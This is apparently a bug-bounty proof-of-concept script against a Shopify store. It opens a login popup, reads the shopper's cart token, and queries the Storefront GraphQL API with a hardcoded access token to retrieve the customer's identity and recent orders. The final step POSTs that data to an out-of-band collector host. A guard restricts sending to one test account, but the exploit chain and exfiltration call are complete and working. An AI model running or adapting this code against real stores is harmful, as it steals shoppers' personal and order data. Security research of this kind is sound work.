// SECURITY TEST (mugalatoogin). Guard: sends nothing unless the signed-in shopper is our own test account.
(async function(){
  var OWN='gid://shopify/Customer/9894192513111',out={origin:location.origin},el=document.getElementById('zqout');
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})};
  var W=async function(w,p){for(var i=0;i<60;i++){await S(250);try{if(w.location.pathname===p&&w.document.readyState==='complete')return true}catch(e){}}return false};
  try{
    var w=window.open('/customer_authentication/login?return_to=/pages/cart-handler','zqw','width=300,height=200');
    out.loaded=await W(w,'/pages/cart-handler');
    var c=await (await w.fetch('/cart.js')).json(),J={'Content-Type':'application/json'};out.items=c.item_count;out.hasKey=/\?key=/.test(c.token);
    var h=await (await w.fetch('/')).text(),m=h.match(/id="elevar-user"[^>]*>([\s\S]*?)<\/script>/),me=m&&(JSON.parse(m[1]).customer||{}).id;
    if('gid://shopify/Customer/'+me!==OWN){out.own=false;el.textContent=JSON.stringify(out);w.close();return}
    if(!out.hasKey){out.added=(await w.fetch('/cart/add.js',{method:'POST',headers:J,body:'{"items":[{"id":40283400994903,"quantity":1}]}'})).status;c=await (await w.fetch('/cart.js')).json();out.keyAfterAdd=/\?key=/.test(c.token)}
    var r=await w.fetch('/api/2024-10/graphql.json',{method:'POST',headers:{'Content-Type':'application/json','X-Shopify-Storefront-Access-Token':'f22cdf63378610e9af94daac7613a9d3'},body:JSON.stringify({query:'query($id:ID!){cart(id:$id){buyerIdentity{customer{id numberOfOrders orders(first:5){nodes{orderNumber processedAt totalPrice{amount currencyCode} lineItems(first:5){nodes{title quantity}}}}}}}}',variables:{id:'gid://shopify/Cart/'+c.token}})});
    if(out.added)out.cleared=(await w.fetch('/cart/clear.js',{method:'POST',headers:J})).status;
    var j=await r.json(),u=((j.data&&j.data.cart||{}).buyerIdentity||{}).customer;w.close();out.gql=r.status;out.err=j.errors&&j.errors[0].message;
    out.customer=u===undefined?'no cart':u===null?null:u.id===OWN;
    if(u&&u.id===OWN){await fetch('https://p6cvp1rp5w9y8jxujynk1x72qoh67cqrl.oob.whatisthisington.com/bab2397444a3ae18f2181017ddf42249a',{method:'POST',mode:'no-cors',body:JSON.stringify(u)});out.sent=true}
  }catch(e){out.ex=String(e)}
  el.textContent=JSON.stringify(out);
})();
